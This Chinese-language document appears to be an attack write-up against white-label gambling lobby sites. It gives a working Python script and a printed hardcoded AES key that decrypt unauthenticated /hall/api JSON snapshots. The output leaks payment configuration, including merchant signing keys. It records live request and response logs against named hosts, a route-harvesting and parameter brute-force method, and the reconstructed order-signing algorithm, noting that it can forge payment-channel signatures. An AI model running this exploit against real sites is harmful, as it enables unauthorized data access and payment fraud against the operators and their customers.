# 白标博彩 SaaS 大厅 /hall/api/**.json 静态快照非预期 + AES 离线解密（sign_key 泄露）

## 0. 原理与前提
- 这类白标大厅（pig4cloud 框架，Cocos Creator + Vue3/Vite）把后端接口的返回结果**落成静态快照文件**放在 OSS/CDN 的 `/hall/api/<接口路径>.json`。
- `/hall` 网关对 `*.json` 静态对象不做鉴权、不做签名校验：匿名 GET 直接 200。
- 密文为 base64(AES-128-ECB/PKCS7)，密钥硬编码在公开前端 bundle：`window.atob("dGhhbmtzLHBpZzRjbG91ZA==")` = `thanks,pig4cloud`。
- 前提：目标可达、走 `/hall` 前缀；无需任何账号/Token/Cookie。

## 1. 复现脚本
```python
#!/usr/bin/env python3
# pip install pycryptodome requests
import base64, json, re, sys, time
import requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad

KEY  = b'thanks,pig4cloud'
BASE = sys.argv[1] if len(sys.argv) > 1 else 'https://jxyl2.vip'
UA   = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
        '(KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36')

H = {'User-Agent': UA, 'Accept': '*/*'}

def decrypt(raw: bytes) -> dict:
    s = raw.strip()
    s += b'=' * (-len(s) % 4)
    pt = unpad(AES.new(KEY, AES.MODE_ECB).decrypt(base64.b64decode(s)), 16)
    return json.loads(pt)

def snap(path: str):
    r = requests.get(BASE + path, headers=H, timeout=20, verify=False)
    if r.status_code != 200:
        return None, f'{r.status_code} {len(r.content)}B'
    body = r.content.strip()
    if body[:1] == b'{':                      # 个别快照本来就是明文
        return json.loads(body), 'plain'
    try:
        return decrypt(body), 'aes'
    except Exception as e:
        return None, f'undecryptable: {e}'

# 已知种子路由（支付配置快照：泄露 sign_key）
SEEDS = [
    '/hall/api/finance/payTypeV4/currency/USDT/language/en/platformType/5.json',
    '/hall/api/finance/payTypeV4/currency/CNY/language/zh/platformType/5.json',
]

for p in SEEDS:
    obj, how = snap(p)
    print(f'[{"OK" if obj else "MISS"}] {how:14s} {p}')
    if isinstance(obj, dict) and isinstance(obj.get('data'), dict):
        d = obj['data']
        print('   siteCode =', obj.get('siteCode'), '| keys:', list(d)[:12])
        if 'sign_key' in d:
            print('   *** sign_key =', d['sign_key'][:4] + '****(已脱敏)')
    time.sleep(1.2)
```

## 2. 实测请求 / 响应（jxyl2.vip，siteCode=1366）
```
GET /hall/api/finance/payTypeV4/currency/USDT/language/en/platformType/5.json HTTP/1.1
Host: <lobby-host>
User-Agent: Mozilla/5.0 ... Chrome/130.0.0.0 Safari/537.36
Accept: */*

HTTP/1.1 200 OK
Content-Type: application/json
Content-Length: 1112

ZXlKallXUnBJam0...            <-- 纯 base64，无 JSON 花括号
```
解密后（sign_key 已脱敏）：
```json
{"code":1,
 "data":{"chargeBlackList":false,"emailVerify":"","mobileVerify":"",
         "payKind":{...}, "sign_key":"<REDACTED>"},
 "siteCode":"1366","time":1794141034}
```
后端另一路由（`/cocos/config_data.json`）解密可得 siteCode、api_domain、agent_domain、web_bucket_url 等基础设施清单，见 kb 条目 `白标博彩-saas-大厅前端硬编码-aes-密钥解密-cocos-config_data.json-cocos-vue`。

## 3. 判据
1. `200` + `Content-Type: application/json` + body 纯 base64（首字节不是 `{`）；
2. 用 `key=b'thanks,pig4cloud'`、AES-128-ECB/PKCS7 能解出合法 JSON（`{"code":1,...}`）；
3. **阴性对照**：`GET /hall/api/zzz/notexist/default.json` → `404` + 约 310B HTML。若随机路径也返回 200/JSON，说明命中的是兜底页而不是快照，结论作废。

## 4. 扩面方法
- 从首页 bundle 取真实路由：`curl -s https://<host>/assets/theme-*/commonChunk.*.js | grep -oE '"/hall/api/[a-zA-Z0-9_/{}.~-]+'`
- 路径参数做笛卡尔积（currency × language × platformType × 等级/俱乐部/代理 id），末尾补 `.json`。
- jxyl2.vip 实测：1620 次探针 → 278 份可解密明文，含金融、俱乐部、代理等级、充值通道、客服联系方式等全量运营配置。

## 5. sign_key 的下游用途（前端消费点）
- `chunks/assets_main~ff90cf7f.*.js`：`setPayConfig` 取 `sign_key` 存入 store；
- 下单处：`E.sign = d.ZP.genOrderSign(E, this.store.signKey ?? "", Z)`。
- 即：拿到 `sign_key` 后可离线复算充值订单签名，进而构造/篡改下单载荷。该下一步在 1366 租户内未验证，只作方向登记。

## 6. 常见失败原因
| 现象 | 原因 |
|---|---|
| 200 但内容是 index.html/SPA 壳 | 路由或 `.json` 后缀写错，被 rewrite 到首页 |
| 200 但解密 padding error | 该 `.json` 本身是明文 JSON，或密钥非默认值（回 bundle 找 `atob(...)` 实际值） |
| 404 + 310B HTML | 该租户未分发此快照（正常，换路径/换租户） |
| 403 / AccessDenied | 走的是 OSS 直链而非 `/hall` 网关，或桶 ACL 拒绝 |
| 全部路径都 200 且内容相同 | 兜底页命中，必须做第 3 步阴性对照 |
| 返回 410099「device has been logged out」 | 打到的是 api_domain 网关而非大厅域名的 OSS 静态 /hall 前缀 |

---

## 7. 复验与增量：https://8cc131.com（siteCode=2288，2026-11-11）

### 7.1 复验基线
```
curl -s -D - --noproxy '*' -o base.json \
  'https://8cc131.com/hall/api/finance/payTypeV4/currency/USDT/language/en/platformType/5.json'

HTTP/1.1 200
content-type: application/json
x-oss-object-type: Normal
x-oss-request-id: 6AF4B417...
last-modified: Wed, 11 Nov 2026 16:18:53 GMT
cache-control: s-maxage=600,max-age=0,public
content-length: 1836
```
body 为纯 base64（`QtvoSoIJgiFuYVsveeN4A/TEc0ZbBbQWM7...`）。
→ `x-oss-*` 响应头直接证明：该租户 `/hall` 前缀整体由阿里云 OSS 静态桶托管，不走网关鉴权。

### 7.2 阴性对照
```
GET /hall/api/zz-nonexist-9137.json  -> 404 text/html 310B
GET /zz1.json /zz2.json /zz3.json    -> 404 310B
```
参数矩阵：CNY/TRY/BRL/INR × en/zh × platformType 1-4,6-9 全 404；**只有 USDT/en/5 与 USDT/zh/5 两个组合存在**（预生成快照是有限集合，单组合 404 不代表整站没有）。

### 7.3 解密结果
```json
{"code":1,"siteCode":"2288","time":1794413933,
 "data":{"chargeBlackList":false,"emailVerify":"","mobileVerify":"",
         "payKind":{"list":[
            {"payname":"蓝盛USDT","payplatformid":1020189,...},
            {"payname":"IPay USDT","payplatformid":630187,...}]},
         "sign_key":"<REDACTED>"}}
```
`siteCode=2288`，`sign_key` 为商户侧支付下单签名密钥（真实值已脱敏入 <REDACTED>）。

### 7.4 sign_key 的真实消费点与算法（8cc131 前端还原）
文件：`/assets/theme-0/optimized-chunk-member-interaction.BLnUtOrL.js`（md5 60d2266ce3a33ab559df0a3a54256321）
```js
Lg=(e,t)=>{
  let n=Object.keys(e).sort((a,b)=>a.localeCompare(b)).map(k=>`${k}=${e[k]}`).join(`&`);
  return n+=`&key=`+t, ms.md5(n)
}
```
调用点全部是 `channelData[].url` 指向的第三方支付通道 `/pay/wallet/{bppay,bobi,...}/...`；同一文件对 payType `503/126/128` 把该 `sign_key` 字面量直接硬编码在 JS 里（说明前端本身就持有商户密钥）。签名模型：`md5(sorted(k=v 用 & 连接) + "&key=" + signKey)`。

### 7.5 阴性结论（重要，别误用）
`sign_key` **不参与 /hall 网关鉴权**：
```
POST https://<api_domain>/hall/api/finance/pay/getPayChannel
Host: <api_domain>
siteCode: 2288
Content-Type: application/json

{"currency":"USDT","language":"en","platformType":"5"}                     -> 200 145B
{"currency":"USDT","language":"en","platformType":"5","sign":"<按 Lg 自算>"} -> 200 145B
```
两者回显完全一致：`{"err_code":410099,"msg":"The current device has been logged out, please log in again"}`。
→ 该密钥只能用于伪造第三方支付通道 `/pay/wallet/*` 的商户侧签名，不能拿它绕过 /hall 的登录/鉴权。所谓「sign_key 可越权调 /hall」这条路线已证否。